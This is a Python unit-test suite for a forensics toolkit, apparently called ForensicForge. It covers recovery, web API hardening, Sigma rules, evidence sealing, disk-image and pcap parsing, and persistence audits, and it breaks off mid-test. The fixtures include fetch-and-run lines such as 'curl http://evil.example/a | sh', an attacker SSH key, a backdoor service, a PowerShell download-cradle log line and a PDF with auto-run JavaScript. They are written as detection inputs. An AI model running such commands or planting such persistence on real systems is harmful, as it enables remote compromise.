import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

import ForensicForge as ff


class RecoveryTests(unittest.TestCase):
    def setUp(self):
        temp = tempfile.TemporaryDirectory()
        self.addCleanup(temp.cleanup)
        self.path = Path(temp.name) / "sample.bin"
        self.seen = set()

    def save(self, data):
        return ff.save_dedup(str(self.path), data, self.seen)

    def test_collision_preserves_both_files(self):
        self.path.write_bytes(b"original")
        self.assertTrue(self.save(b"new"))
        self.assertEqual(self.path.read_bytes(), b"original")
        self.assertEqual(self.path.with_name("sample_1.bin").read_bytes(), b"new")

    def test_repeat_content(self):
        self.assertTrue(self.save(b"data"))
        self.assertFalse(self.save(b"data"))

    def test_retry_after_open_failure(self):
        with patch("builtins.open", side_effect=PermissionError):
            with self.assertRaises(PermissionError):
                self.save(b"data")
        self.assertTrue(self.save(b"data"))

    def test_unaligned_position(self):
        self.path.write_bytes(bytes(range(256)) * 4)
        with self.path.open("rb", buffering=0) as f:
            f.seek(23)
            self.assertEqual(ff.read_at(f.fileno(), 511, 2), bytes([255, 0]))
            self.assertEqual(f.tell(), 23)

    def test_invalid_sizes(self):
        for size in (-1, 0, 128 * 1024**2 + 1):
            with patch.object(ff.os, "lseek", side_effect=AssertionError):
                self.assertEqual(ff.read_at(-1, 0, size), b"")


# ==============================================================================
# ForensicForge v3.0 Verification Suite (Additive — preserves all original tests)
# ==============================================================================
import hashlib
import json
import struct
import threading
import urllib.error
import urllib.request
import uuid
import zipfile
import zlib


def _make_png_chunk(ctype: bytes, data: bytes) -> bytes:
    crc = zlib.crc32(ctype + data) & 0xFFFFFFFF
    return struct.pack(">I", len(data)) + ctype + data + struct.pack(">I", crc)


def _make_synthetic_png(corrupt_gap: bytes = b"") -> bytes:
    sig = b"\x89PNG\r\n\x1a\n"
    ihdr = _make_png_chunk(b"IHDR", struct.pack(">IIBBBBB", 1, 1, 8, 2, 0, 0, 0))
    raw_px = b"\x00\xff\x00\x00"
    idat = _make_png_chunk(b"IDAT", zlib.compress(raw_px))
    iend = _make_png_chunk(b"IEND", b"")
    return sig + ihdr + corrupt_gap + idat + iend


def _make_synthetic_pdf() -> bytes:
    return (
        b"%PDF-1.7\n"
        b"1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n"
        b"2 0 obj\n<< /Type /Pages /Count 0 >>\nendobj\n"
        b"xref\n0 3\n0000000000 65535 f \n"
        b"trailer\n<< /Size 3 /Root 1 0 R >>\nstartxref\n9\n%%EOF\n"
    )


def _make_synthetic_jpeg() -> bytes:
    # Minimal valid SOI + APP0 + SOS + scan data + EOI
    app0 = b"\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00"
    sos = b"\xff\xda\x00\x08\x01\x01\x00\x00\x3f\x00"
    return b"\xff\xd8" + app0 + sos + b"\x12\x34\x56\x78\x00\xff\x00\x99" + b"\xff\xd9"


class WebSecurityTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name) / "out"
        self.evil = Path(self.tmp.name) / "out_evil"
        self.root.mkdir()
        self.evil.mkdir()
        (self.root / "safe.txt").write_text("SAFE_CONTENT", encoding="utf-8")
        (self.evil / "secret.txt").write_text("EVIL_SECRET", encoding="utf-8")
        self.srv, self.token, self.allowed = ff.build_web_server(port=0, allowed_root=str(self.root))
        self.port = self.srv.server_address[1]
        self.t = threading.Thread(target=self.srv.serve_forever, daemon=True)
        self.t.start()
        self.addCleanup(self._stop_srv)

    def _stop_srv(self):
        self.srv.shutdown()
        self.srv.server_close()

    def _req(self, path, method="GET", headers=None, body=None):
        url = f"http://127.0.0.1:{self.port}{path}"
        req = urllib.request.Request(url, data=body, method=method, headers=headers or {})
        try:
            with urllib.request.urlopen(req, timeout=5) as r:
                return r.status, r.read().decode("utf-8", errors="replace"), dict(r.headers)
        except urllib.error.HTTPError as e:
            with e:
                return e.code, e.read().decode("utf-8", errors="replace"), dict(e.headers)

    def test_safe_resolve_blocks_prefix_confusion_and_traversal(self):
        self.assertIsNotNone(ff.safe_resolve_under_root(str(self.root), "safe.txt"))
        self.assertIsNone(ff.safe_resolve_under_root(str(self.root), str(self.evil / "secret.txt")))
        self.assertIsNone(ff.safe_resolve_under_root(str(self.root), "../out_evil/secret.txt"))
        self.assertIsNone(ff.safe_resolve_under_root(str(self.root), "safe.txt\x00.png"))

    def test_index_injects_token_and_security_headers(self):
        code, body, hdrs = self._req("/")
        self.assertEqual(code, 200)
        self.assertIn(self.token, body)
        self.assertEqual(hdrs.get("X-Content-Type-Options"), "nosniff")
        self.assertEqual(hdrs.get("X-Frame-Options"), "DENY")

    def test_api_rejects_missing_token(self):
        code, _, _ = self._req("/api/status")
        self.assertEqual(code, 403)
        code2, _, _ = self._req("/api/start", method="POST", body=b"{}")
        self.assertEqual(code2, 403)

    def test_api_rejects_bad_host_header(self):
        code, _, _ = self._req("/api/status", headers={"Host": "evil.attacker.com", "X-ForensicForge-Token": self.token})
        self.assertEqual(code, 403)

    def test_api_rejects_bad_origin_on_post(self):
        code, _, _ = self._req(
            "/api/stop", method="POST",
            headers={"Origin": "https://evil.example", "X-ForensicForge-Token": self.token, "Content-Type": "application/json"},
            body=b"{}",
        )
        self.assertEqual(code, 403)

    def test_preview_allows_safe_and_blocks_evil_prefix(self):
        hdr = {"X-ForensicForge-Token": self.token}
        code_ok, body_ok, _ = self._req("/api/preview?name=safe.txt", headers=hdr)
        self.assertEqual(code_ok, 200)
        self.assertIn("SAFE_CONTENT", body_ok)

        evil_out = urllib.parse.quote(str(self.evil))
        code_bad, body_bad, _ = self._req(f"/api/preview?out={evil_out}&name=secret.txt", headers=hdr)
        self.assertEqual(code_bad, 403)
        self.assertNotIn("EVIL_SECRET", body_bad)

    def test_web_repair_preserves_original_and_writes_history(self):
        import time
        folder = self.root / "case"
        folder.mkdir()
        original = folder / "events.json"
        original.write_bytes(b"[1,2,3]\x00\x00")
        headers = {"X-ForensicForge-Token": self.token, "Content-Type": "application/json"}
        body = json.dumps({"mode": "repair", "device": "", "out": str(folder)}).encode()
        code, response, _ = self._req("/api/start", method="POST", headers=headers, body=body)
        self.assertEqual(code, 200, response)
        deadline = time.monotonic() + 10
        while time.monotonic() < deadline:
            code, response, _ = self._req("/api/status", headers=headers)
            self.assertEqual(code, 200)
            if not json.loads(response)["running"]:
                break
            time.sleep(0.05)
        else:
            self.fail("Repair did not finish")
        fixed = folder / "Repaired Openable" / "events.json"
        self.assertEqual(original.read_bytes(), b"[1,2,3]\x00\x00")
        self.assertEqual(fixed.read_bytes(), b"[1,2,3]")
        history = json.loads((folder / "Repair History.json").read_text(encoding="utf-8"))
        action = history["actions"][0]
        self.assertTrue(action["original_preserved"])
        self.assertEqual(action["original_sha256"], hashlib.sha256(original.read_bytes()).hexdigest())
        self.assertEqual(action["repaired_sha256"], hashlib.sha256(fixed.read_bytes()).hexdigest())

    def test_post_rejects_oversized_payload(self):
        big = b"{" + b"a" * 70000 + b"}"
        code, _, _ = self._req(
            "/api/start", method="POST",
            headers={"X-ForensicForge-Token": self.token, "Content-Type": "application/json"},
            body=big,
        )
        self.assertEqual(code, 413)


class CheckpointTests(unittest.TestCase):
    def test_checkpoint_persists_blocks_and_hashes(self):
        self.assertIsNotNone(ff.fcp)
        with tempfile.TemporaryDirectory() as td:
            jk = ff.fcp.make_job_key("test.img", 0, 10, False)
            st = ff.fcp.CheckpointStore(td, jk, "test.img", 0, 10, False)
            st.mark_block_done(0, ["aaa111", "bbb222"], files_saved=2)
            st.mark_block_done(2, ["ccc333"], files_saved=3)
            st.mark_status("stopped", files_saved=3)
            st.close()

            st2 = ff.fcp.CheckpointStore(td, jk, "test.img", 0, 10, False)
            self.assertEqual(st2.load_completed_blocks(), {0, 2})
            self.assertEqual(st2.load_seen_hashes(), {"aaa111", "bbb222", "ccc333"})
            s = st2.summary()
            self.assertEqual(s["completed_blocks"], 2)
            self.assertEqual(s["unique_hashes"], 3)
            st2.close()


class IntelAndCustodyTests(unittest.TestCase):
    def test_sigma_builtin_and_custom_yaml(self):
        self.assertIsNotNone(ff.fic)
        with tempfile.TemporaryDirectory() as td:
            ev = Path(td) / "security.csv"
            ev.write_text(
                "time,EventID,msg\n"
                "2026-12-25,1102,The audit log was cleared by admin\n"
                "2026-12-25,4104,powershell FromBase64String DownloadString\n"
                "2026-12-25,4688,custom_beacon_token launched\n",
                encoding="utf-8",
            )
            rdir = Path(td) / "rules"
            rdir.mkdir()
            (rdir / "custom.yml").write_text(
                "title: Custom Beacon Detection\n"
                "id: custom-beacon-1\n"
                "level: high\n"
                "tags:\n  - attack.t1071.001\n"
                "detection:\n  selection:\n    - 'custom_beacon_token'\n",
                encoding="utf-8",
            )
            res = ff.fic.run_sigma_scan(td, td, rules_dir=str(rdir), log_fn=lambda *_: None)
            ids = {a["rule_id"] for a in res["alerts"]}
            self.assertIn("ff-sig-1102", ids)
            self.assertIn("ff-sig-4104", ids)
            self.assertIn("custom-beacon-1", ids)

    def test_stix_bundle_and_case_json(self):
        with tempfile.TemporaryDirectory() as td:
            (Path(td) / "artifact.bin").write_bytes(b"forensic_artifact")
            (Path(td) / "Forensic Recovery Report.txt").write_text(
                "https://evil.example.org/payload\nanalyst@example.com\n", encoding="utf-8"
            )
            bundle = ff.fic.export_stix_bundle(td, log_fn=lambda *_: None)
            self.assertEqual(bundle["type"], "bundle")
            types = {o["type"] for o in bundle["objects"]}
            self.assertTrue({"identity", "indicator", "report"}.issubset(types))
            self.assertTrue((Path(td) / "case.json").is_file())

    def test_merkle_custody_seal_and_tamper_detection(self):
        with tempfile.TemporaryDirectory() as td:
            f1 = Path(td) / "evidence_a.bin"
            f2 = Path(td) / "evidence_b.txt"
            f1.write_bytes(b"ALPHA")
            f2.write_text("BETA", encoding="utf-8")
            sp, seal = ff.fic.seal_case_manifest(td, hmac_key="unit-test-secret", log_fn=lambda *_: None)
            self.assertEqual(seal["file_count"], 2)
            self.assertTrue(ff.fic.verify_custody_seal(sp, hmac_key="unit-test-secret", log_fn=lambda *_: None)["valid"])
            # Wrong HMAC key must fail
            self.assertFalse(ff.fic.verify_custody_seal(sp, hmac_key="wrong-key", log_fn=lambda *_: None)["valid"])
            # Tampering a file must fail and pinpoint modified file
            f2.write_text("BETA_TAMPERED", encoding="utf-8")
            vr = ff.fic.verify_custody_seal(sp, hmac_key="unit-test-secret", log_fn=lambda *_: None)
            self.assertFalse(vr["valid"])
            self.assertEqual(len(vr["modified"]), 1)
            self.assertEqual(vr["modified"][0]["path"], "evidence_b.txt")


class VDiskAndFSTests(unittest.TestCase):
    def test_qcow2_header_and_sparse_logical_read(self):
        self.assertIsNotNone(ff.fvf)
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "disk.qcow2"
            # cluster_bits=12 (4096B), virtual_size=8192B, L1@4096, L2@8192, data@12288
            hdr = bytearray(104)
            hdr[:4] = b"QFI\xfb"
            struct.pack_into(">IQIIQIIQQIIQ", hdr, 4, 3, 0, 0, 12, 8192, 0, 1, 4096, 0, 0, 0, 0)
            buf = bytearray(16384)
            buf[:104] = hdr
            struct.pack_into(">Q", buf, 4096, 8192)        # L1[0] -> L2 at 8192
            struct.pack_into(">Q", buf, 8192, 12288)       # L2[0] -> cluster 0 at 12288 (cluster 1 unallocated!)
            buf[12288:12299] = b"HELLO_QCOW2"
            p.write_bytes(buf)
            info = ff.fvf.inspect_qcow2(str(p))
            self.assertEqual(info["format"], "QCOW2")
            self.assertEqual(info["cluster_size"], 4096)
            self.assertEqual(ff.fvf.read_qcow2_logical(str(p), 0, 11), b"HELLO_QCOW2")
            self.assertEqual(ff.fvf.read_qcow2_logical(str(p), 4096, 16), b"\x00" * 16)

    def test_vmdk_sparse_and_aff4_detection(self):
        with tempfile.TemporaryDirectory() as td:
            vp = Path(td) / "disk.vmdk"
            hdr = bytearray(512)
            hdr[:4] = b"KDMV"
            struct.pack_into("<IIQQQQIQQQ", hdr, 4, 1, 3, 2048, 128, 0, 0, 512, 1, 2, 0)
            vp.write_bytes(hdr)
            vi = ff.fvf.inspect_vmdk(str(vp))
            self.assertEqual(vi["format"], "VMDK-Sparse")
            self.assertEqual(vi["virtual_size_bytes"], 2048 * 512)

            ap = Path(td) / "case.aff4"
            with zipfile.ZipFile(ap, "w") as zf:
                zf.writestr("container.description", "urn:aff4#test")
                zf.writestr("segment0", b"data")
            ai = ff.fvf.inspect_aff4(str(ap))
            self.assertEqual(ai["format"], "AFF4")
            self.assertEqual(ai["segment_count"], 2)

    def test_vhdx_header_metadata_and_bat(self):
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "kali.vhdx"
            buf = bytearray(0x60000)
            buf[:8] = b"vhdxfile"
            buf[0x10000:0x10004] = b"head"
            struct.pack_into("<Q", buf, 0x10008, 5)
            buf[0x20000:0x20004] = b"head"
            struct.pack_into("<Q", buf, 0x20008, 9)  # Higher seq wins!
            # Region table at 0x30000
            buf[0x30000:0x30004] = b"regi"
            struct.pack_into("<I", buf, 0x30008, 2)
            buf[0x30010:0x30020] = ff.fvf.VHDX_BAT_GUID
            struct.pack_into("<QII", buf, 0x30020, 0x40000, 4096, 1)
            buf[0x30030:0x30040] = ff.fvf.VHDX_META_GUID
            struct.pack_into("<QII", buf, 0x30040, 0x50000, 4096, 1)
            # BAT: 2 entries, first allocated (state=6)
            struct.pack_into("<Q", buf, 0x40000, 6)
            struct.pack_into("<Q", buf, 0x40008, 0)
            # Metadata table at 0x50000
            buf[0x50000:0x50008] = b"metadata"
            struct.pack_into("<H", buf, 0x5000A, 2)
            buf[0x50020:0x50030] = ff.fvf.VHDX_META_FILE_PARAMS
            struct.pack_into("<II", buf, 0x50030, 0x100, 8)
            buf[0x50040:0x50050] = ff.fvf.VHDX_META_VDISK_SIZE
            struct.pack_into("<II", buf, 0x50050, 0x120, 8)
            struct.pack_into("<I", buf, 0x50100, 2 * 1024 * 1024)
            struct.pack_into("<Q", buf, 0x50120, 80 * 1024**3)
            p.write_bytes(buf)
            info = ff.fvf.inspect_vhdx(str(p))
            self.assertEqual(info["format"], "VHDX")
            self.assertEqual(info["active_header_seq"], 9)
            self.assertEqual(info["virtual_size_gb"], 80.0)
            self.assertEqual(info["bat_allocated_blocks"], 1)

    def test_ext4_deleted_inode_and_btrfs_superblock(self):
        with tempfile.TemporaryDirectory() as td:
            ep = Path(td) / "test.ext4"
            buf = bytearray(64 * 1024)
            # Superblock at 1024 (block_size=4096 -> log_bsize=2)
            struct.pack_into("<II", buf, 1024 + 0x00, 128, 16)
            struct.pack_into("<I", buf, 1024 + 0x18, 2)
            struct.pack_into("<III", buf, 1024 + 0x20, 16, 16, 16)
            struct.pack_into("<H", buf, 1024 + 0x38, 0xEF53)
            struct.pack_into("<H", buf, 1024 + 0x58, 128)
            buf[1024 + 0x68:1024 + 0x78] = uuid.UUID("11111111-2222-3333-4444-555555555555").bytes
            buf[1024 + 0x78:1024 + 0x82] = b"KALI_TEST\x00"
            # GDT at block 1 (4096): inode table starts at block 2 (8192)
            struct.pack_into("<I", buf, 4096 + 8, 2)
            # Deleted inode #3 at 8192 + 2*128
            ino = 8192 + 2 * 128
            struct.pack_into("<H", buf, ino, 0o100644)
            struct.pack_into("<I", buf, ino + 4, 4242)
            struct.pack_into("<II", buf, ino + 16, 1700000000, 1700001000)
            ep.write_bytes(buf)
            ei = ff.fvf.inspect_ext4(str(ep))
            self.assertEqual(ei["format"], "ext4")
            self.assertEqual(ei["volume_label"], "KALI_TEST")
            self.assertEqual(len(ei["deleted_inodes_group0"]), 1)
            self.assertEqual(ei["deleted_inodes_group0"][0]["inode"], 3)
            self.assertEqual(ei["deleted_inodes_group0"][0]["size"], 4242)

            bp = Path(td) / "test.btrfs"
            bbuf = bytearray(0x11000)
            bbuf[0x10040:0x10048] = b"_BHRfS_M"
            bbuf[0x10020:0x10030] = uuid.UUID("aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee").bytes
            struct.pack_into("<Q", bbuf, 0x10048, 42)
            struct.pack_into("<Q", bbuf, 0x10070, 100 * 1024**2)
            bbuf[0x1012B:0x10134] = b"BTRFS_LAB"
            bp.write_bytes(bbuf)
            bi = ff.fvf.inspect_btrfs(str(bp))
            self.assertEqual(bi["format"], "Btrfs")
            self.assertEqual(bi["volume_label"], "BTRFS_LAB")
            self.assertEqual(bi["generation"], 42)


class ParallelAndStitchTests(unittest.TestCase):
    def test_png_bifragment_gap_stitcher(self):
        self.assertIsNotNone(ff.fps)
        corrupted = b"\x00\xDE\xAD\xBE\xEF" * 40
        raw = b"noise" + _make_synthetic_png(corrupt_gap=corrupted) + b"trailing"
        stitched, meta = ff.fps.stitch_png_chunks(raw)
        self.assertIsNotNone(stitched)
        self.assertTrue(meta["valid"])
        self.assertEqual(meta["gaps_skipped"], 1)
        self.assertEqual(meta["chunks_ok"], 3)
        self.assertEqual(stitched, _make_synthetic_png(corrupt_gap=b""))

    def test_pdf_and_jpeg_validators(self):
        pdf_raw = b"JUNK" + _make_synthetic_pdf() + b"TAIL_GARBAGE"
        pdf_out, pm = ff.fps.validate_pdf_structure(pdf_raw)
        self.assertTrue(pm["valid"])
        self.assertTrue(pdf_out.endswith(b"%%EOF\n"))

        jpg_raw = b"HDR" + _make_synthetic_jpeg() + b"AFTER_EOI"
        jpg_out, jm = ff.fps.validate_jpeg_stream(jpg_raw)
        self.assertTrue(jm["valid"])
        self.assertTrue(jpg_out.startswith(b"\xff\xd8"))
        self.assertTrue(jpg_out.endswith(b"\xff\xd9"))

    def test_parallel_carver_recovers_all_formats_across_boundary(self):
        with tempfile.TemporaryDirectory() as td:
            img = Path(td) / "mixed.img"
            # Place PDF, fragmented PNG, and JPEG across 1 MB chunk boundary!
            pad1 = b"\x00" * (1024 * 1024 - 16)
            blob = pad1 + _make_synthetic_pdf() + b"\x11" * 1024 + _make_synthetic_png(corrupt_gap=b"\xaa" * 64) + b"\x22" * 1024 + _make_synthetic_jpeg() + b"\x00" * 4096
            img.write_bytes(blob)
            out = Path(td) / "out"
            summary = ff.fps.parallel_carve_file(str(img), str(out), workers=3, chunk_mb=1, overlap_mb=1, log_fn=lambda *_: None)
            self.assertEqual(summary["counts"]["pdf"], 1)
            self.assertEqual(summary["counts"]["png"], 1)
            self.assertEqual(summary["counts"]["jpg"], 1)
            self.assertEqual(summary["png_gaps_repaired"], 1)

    def test_all_16_embedded_engines_loaded(self):
        for attr in ("fde", "flo", "fec", "feb", "fea", "fad", "fit", "fce", "fmc", "fts", "frl", "fsz", "fcp", "fic", "fvf", "fps"):
            self.assertIsNotNone(getattr(ff, attr), f"Engine {attr} failed to load")


# ==============================================================================
# ForensicForge v4.0 Verification Suite (Additive — preserves all v1-v3 tests)
# ==============================================================================
import sqlite3


def _build_eth_ipv4_pkt(proto: int, src_port: int, dst_port: int, payload: bytes) -> bytes:
    eth = b"\x00" * 12 + b"\x08\x00"
    if proto == 17:
        l4 = struct.pack(">HHHH", src_port, dst_port, 8 + len(payload), 0) + payload
    else:
        l4 = struct.pack(">HHIIBBHHH", src_port, dst_port, 1, 0, (5 << 4), 0x18, 8192, 0, 0) + payload
    total_len = 20 + len(l4)
    ip = struct.pack(">BBHHHBBH4s4s", 0x45, 0, total_len, 1, 0, 64, proto, 0, b"\x0a\x00\x00\x01", b"\x08\x08\x08\x08")
    return eth + ip + l4


class V4EngineTests(unittest.TestCase):
    def test_all_19_embedded_engines_loaded(self):
        attrs = ("fde", "flo", "fec", "feb", "fea", "fad", "fit", "fce", "fmc", "fts", "frl", "fsz", "fcp", "fic", "fvf", "fps", "f4c", "f4w", "f4b")
        for a in attrs:
            self.assertIsNotNone(getattr(ff, a), f"Engine {a} failed to load")

    @unittest.skipUnless(ff.f4c.HAS_CRYPTOGRAPHY, "optional cryptography package not installed")
    def test_ed25519_keygen_seal_verify_and_tamper(self):
        self.assertTrue(ff.f4c.HAS_CRYPTOGRAPHY)
        with tempfile.TemporaryDirectory() as td:
            kdir = Path(td) / "keys"
            cdir = Path(td) / "case"
            cdir.mkdir()
            (cdir / "ev.txt").write_text("ORIGINAL_EVIDENCE", encoding="utf-8")
            priv, pub = ff.f4c.generate_ed25519_keypair(str(kdir), log_fn=lambda *_: None)
            _, pub_other = ff.f4c.generate_ed25519_keypair(str(kdir / "other"), log_fn=lambda *_: None)
            sp, _ = ff.f4c.seal_case_ed25519(str(cdir), priv, log_fn=lambda *_: None)
            self.assertTrue(ff.f4c.verify_case_ed25519(sp, pub, log_fn=lambda *_: None)["valid"])
            self.assertFalse(ff.f4c.verify_case_ed25519(sp, pub_other, log_fn=lambda *_: None)["sig_ok"])
            (cdir / "ev.txt").write_text("MODIFIED_EVIDENCE", encoding="utf-8")
            self.assertFalse(ff.f4c.verify_case_ed25519(sp, pub, log_fn=lambda *_: None)["merkle_ok"])

    def test_pcap_extracts_dns_http_tls_sni_and_auth(self):
        with tempfile.TemporaryDirectory() as td:
            # DNS query: beacon.example.org
            dns_q = b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x06beacon\x07example\x03org\x00\x00\x01\x00\x01"
            p_dns = _build_eth_ipv4_pkt(17, 50000, 53, dns_q)
            # HTTP GET + Authorization Basic
            http_p = b"GET /admin HTTP/1.1\r\nHost: corp.example.net\r\nAuthorization: Basic dXNlcjpwYXNz\r\n\r\n"
            p_http = _build_eth_ipv4_pkt(6, 51000, 80, http_p)
            # TLS ClientHello with SNI: vault.example.io
            sni_name = b"vault.example.io"
            sni_ext = struct.pack(">HHHBH", 0, len(sni_name) + 5, len(sni_name) + 3, 0, len(sni_name)) + sni_name
            ch_body = b"\x03\x03" + b"\x00" * 32 + b"\x00" + b"\x00\x02\x13\x01" + b"\x01\x00" + struct.pack(">H", len(sni_ext)) + sni_ext
            hs = b"\x01" + len(ch_body).to_bytes(3, "big") + ch_body
            tls_rec = b"\x16\x03\x01" + struct.pack(">H", len(hs)) + hs
            p_tls = _build_eth_ipv4_pkt(6, 52000, 443, tls_rec)

            ghdr = struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1)
            pcap = ghdr + b"".join(struct.pack("<IIII", 0, 0, len(fr), len(fr)) + fr for fr in (p_dns, p_http, p_tls))
            pp = Path(td) / "cap.pcap"
            pp.write_bytes(pcap)
            res = ff.f4c.parse_pcap_file(str(pp), out_dir=td, log_fn=lambda *_: None)
            self.assertEqual(res["packets_parsed"], 3)
            self.assertIn("beacon.example.org", res["dns_queries"])
            self.assertIn("vault.example.io", res["tls_sni"])
            self.assertEqual(res["http_requests"][0]["host"], "corp.example.net")
            self.assertTrue(any("Basic " in c["value"] for c in res["cleartext_auth"]))

    def test_usn_journal_v2_and_userassist_and_amcache(self):
        with tempfile.TemporaryDirectory() as td:
            fname = "payload_dropper.exe".encode("utf-16le")
            rlen = 60 + len(fname)
            rec = bytearray(rlen)
            struct.pack_into("<IHH", rec, 0, rlen, 2, 0)
            struct.pack_into("<QQqQI", rec, 8, 42, 5, 1024, 133700000000000000, 0x100 | 0x01)
            struct.pack_into("<HH", rec, 56, len(fname), 60)
            rec[60:] = fname
            up = Path(td) / "UsnJrnl.bin"
            up.write_bytes(bytes(rec))
            ur = ff.f4w.parse_usn_journal(str(up), out_dir=td, log_fn=lambda *_: None)
            self.assertEqual(ur["record_count"], 1)
            self.assertEqual(ur["records"][0]["filename"], "payload_dropper.exe")
            self.assertIn("FILE_CREATE", ur["records"][0]["reasons"])

            self.assertEqual(ff.f4w.decode_userassist_rot13("hfre.rkr"), "user.exe")
            am = Path(td) / "Amcache.hve"
            am.write_bytes("C:\\Temp\\suspicious_bin.exe".encode("utf-16le") + b"\x00\x00" + b"0123456789abcdef0123456789abcdef01234567")
            ar = ff.f4w.triage_amcache_shimcache(str(am), log_fn=lambda *_: None)
            self.assertIn("C:\\Temp\\suspicious_bin.exe", ar["executable_paths"])
            self.assertEqual(len(ar["sha1_candidates"]), 1)

    def test_targeted_triage_and_auto_yara_and_wsl_path(self):
        with tempfile.TemporaryDirectory() as td:
            src = Path(td) / "src"
            src.mkdir()
            sample = src / "malware_sim.bin"
            sample.write_bytes(b"MZ\x90\x00\x03\x00\x00\x00" + b"UniqueC2BeaconPath_v99_xyz\x00" + b"ExfilEndpoint_84920_abc\x00" * 2)
            out = Path(td) / "out"
            tb = ff.f4w.collect_targeted_triage(str(out), source_root=str(src), log_fn=lambda *_: None)
            self.assertEqual(tb["collected"], 1)
            self.assertTrue(Path(tb["zip_path"]).is_file())
            with zipfile.ZipFile(tb["zip_path"], "r") as zf:
                self.assertIn("triage_manifest.json", zf.namelist())

            yr = ff.f4w.generate_yara_rule(str(sample), out_dir=str(out), log_fn=lambda *_: None)
            self.assertTrue(yr["rule"].startswith("rule FF_malware_sim_"))
            self.assertIn("UniqueC2BeaconPath_v99_xyz", yr["rule"])
            self.assertEqual(ff.f4w._win_to_wsl_path(r"J:\Test\hashes.txt"), "/mnt/j/Test/hashes.txt")

    def test_sqlite_wal_parser_and_browser_audit(self):
        with tempfile.TemporaryDirectory() as td:
            # Build synthetic SQLite WAL file (magic=0x377f0682, page_sz=1024)
            wal = Path(td) / "History-wal"
            hdr = struct.pack(">IIIIIIII", 0x377F0682, 3007000, 1024, 1, 11, 22, 33, 44)
            page = b"https://uncommitted.example.org/token admin@corp.example.com" + b"\x00" * 964
            fhdr = struct.pack(">IIIIII", 1, 1, 11, 22, 55, 66)
            wal.write_bytes(hdr + fhdr + page)
            wr = ff.f4b.inspect_sqlite_wal(str(wal), out_dir=td, log_fn=lambda *_: None)
            self.assertTrue(wr["valid"])
            self.assertEqual(wr["frame_count"], 1)
            self.assertIn("https://uncommitted.example.org/token", wr["urls_found"])
            self.assertIn("admin@corp.example.com", wr["emails_found"])

            # Build synthetic Chromium profile with History DB + risky extension manifest
            prof = Path(td) / "profile"
            ext_d = prof / "Extensions" / "abcdef" / "1.0"
            ext_d.mkdir(parents=True)
            (ext_d / "manifest.json").write_text(
                json.dumps({"name": "SpyExt", "version": "1.2", "permissions": ["cookies", "storage"], "host_permissions": ["<all_urls>"]}),
                encoding="utf-8",
            )
            hdb = prof / "History"
            conn = sqlite3.connect(str(hdb))
            conn.execute("CREATE TABLE urls(url TEXT, title TEXT, visit_count INT, last_visit_time INT)")
            conn.execute("INSERT INTO urls VALUES ('https://github.com/pratik-khairnar-sec', 'Pratik', 9, 133700)")
            conn.commit()
            conn.close()
            ba = ff.f4b.audit_browser_artifacts(str(prof), out_dir=td, log_fn=lambda *_: None)
            self.assertEqual(ba["history_rows"], 1)
            self.assertEqual(len(ba["risky_extensions"]), 1)
            self.assertIn("<all_urls>", ba["risky_extensions"][0]["high_risk_permissions"])


# ==============================================================================
# ForensicForge v5.0 Verification Suite (Additive — preserves all v1-v4 tests)
# ==============================================================================
import os as _os


class V5EngineTests(unittest.TestCase):
    def test_all_23_embedded_engines_loaded(self):
        attrs = (
            "fde", "flo", "fec", "feb", "fea", "fad", "fit", "fce", "fmc", "fts",
            "frl", "fsz", "fcp", "fic", "fvf", "fps", "f4c", "f4w", "f4b",
            "f5a", "f5d", "f5c", "f5r",
        )
        for a in attrs:
            self.assertIsNotNone(getattr(ff, a), f"Engine {a} failed to load")

    def test_recycle_bin_i_v2_parser(self):
        with tempfile.TemporaryDirectory() as td:
            orig_path = r"C:\Users\Victim\Desktop\Secret.pdf"
            enc = (orig_path + "\x00").encode("utf-16le")
            buf = struct.pack("<QQQI", 2, 123456, 133700000000000000, len(orig_path) + 1) + enc
            ip = Path(td) / "$IABCDEF.pdf"
            ip.write_bytes(buf)
            res = ff.f5a.scan_recycle_bin(td, out_dir=td, log_fn=lambda *_: None)
            self.assertEqual(res["count"], 1)
            self.assertEqual(res["items"][0]["original_path"], orig_path)
            self.assertEqual(res["items"][0]["original_size_bytes"], 123456)

    def test_linux_and_macos_persistence_audit(self):
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            (root / ".ssh").mkdir()
            (root / ".ssh" / "authorized_keys").write_text("ssh-ed25519 AAAAC3NzaC1l attacker@host\n", encoding="utf-8")
            (root / "etc" / "cron.d").mkdir(parents=True)
            (root / "etc" / "cron.d" / "evil").write_text("* * * * * curl http://evil.example/a | sh\n", encoding="utf-8")
            (root / "etc" / "systemd" / "system").mkdir(parents=True)
            (root / "etc" / "systemd" / "system" / "backdoor.service").write_text("[Service]\nExecStart=/tmp/.hidden -e\n", encoding="utf-8")
            (root / "Library" / "LaunchAgents").mkdir(parents=True)
            (root / "Library" / "LaunchAgents" / "com.evil.plist").write_text("<plist><string>/tmp/.agent</string></plist>", encoding="utf-8")
            (root / "var" / "log").mkdir(parents=True)
            (root / "var" / "log" / "auth.log").write_text("Failed password for root from 203.0.113.10 port 22 ssh2\n", encoding="utf-8")
            (root / ".bash_history").write_text("wget http://evil.example/p | bash\n", encoding="utf-8")
            res = ff.f5a.audit_linux_macos_artifacts(str(root), out_dir=td, log_fn=lambda *_: None)
            self.assertEqual(res["summary"]["ssh_keys"], 1)
            self.assertEqual(res["summary"]["cron_entries"], 1)
            self.assertEqual(res["summary"]["systemd_suspicious"], 1)
            self.assertEqual(res["summary"]["launch_agents"], 1)
            self.assertEqual(res["summary"]["ssh_auth_events"], 1)
            self.assertEqual(res["summary"]["shell_suspicious"], 1)

    def test_malicious_pdf_and_ooxml_macro_triage(self):
        with tempfile.TemporaryDirectory() as td:
            pdf = Path(td) / "dropper.pdf"
            pdf.write_bytes(b"%PDF-1.7\n/OpenAction << /S /JavaScript /JS (app.alert(1)) >>\n/Launch\nhttps://phish.example.org\n%%EOF\n")
            docm = Path(td) / "invoice.docm"
            with zipfile.ZipFile(docm, "w") as zf:
